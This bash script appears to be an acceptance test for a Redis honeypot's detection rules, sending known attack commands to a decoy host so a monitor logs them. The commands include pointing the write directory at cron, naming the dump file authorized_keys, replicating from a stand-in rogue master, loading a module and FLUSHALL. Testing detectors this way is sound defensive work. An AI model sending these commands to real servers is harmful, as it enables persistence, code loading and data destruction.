#!/bin/bash
# Honeypot #2 acceptance H2-37: one command per rule, sent over TCP so redis-wiretap sees it
H=10.20.0.20
date -u +"start %Y-%m-%dT%H:%M:%SZ"
redis-cli -h $H PING
redis-cli -h $H CONFIG SET dir /tmp
redis-cli -h $H CONFIG SET dir /var/spool/cron
redis-cli -h $H CONFIG SET dbfilename authorized_keys
redis-cli -h $H SLAVEOF 192.0.2.1 6379
redis-cli -h $H SLAVEOF NO ONE
redis-cli -h $H MODULE LOAD /nonexistent.so
redis-cli -h $H FLUSHALL
printf 'config get dir\r\nquit\r\n' | timeout 2 nc -q1 $H 6379 >/dev/null 2>&1 || printf 'config get dir\r\n' > /dev/tcp/$H/6379
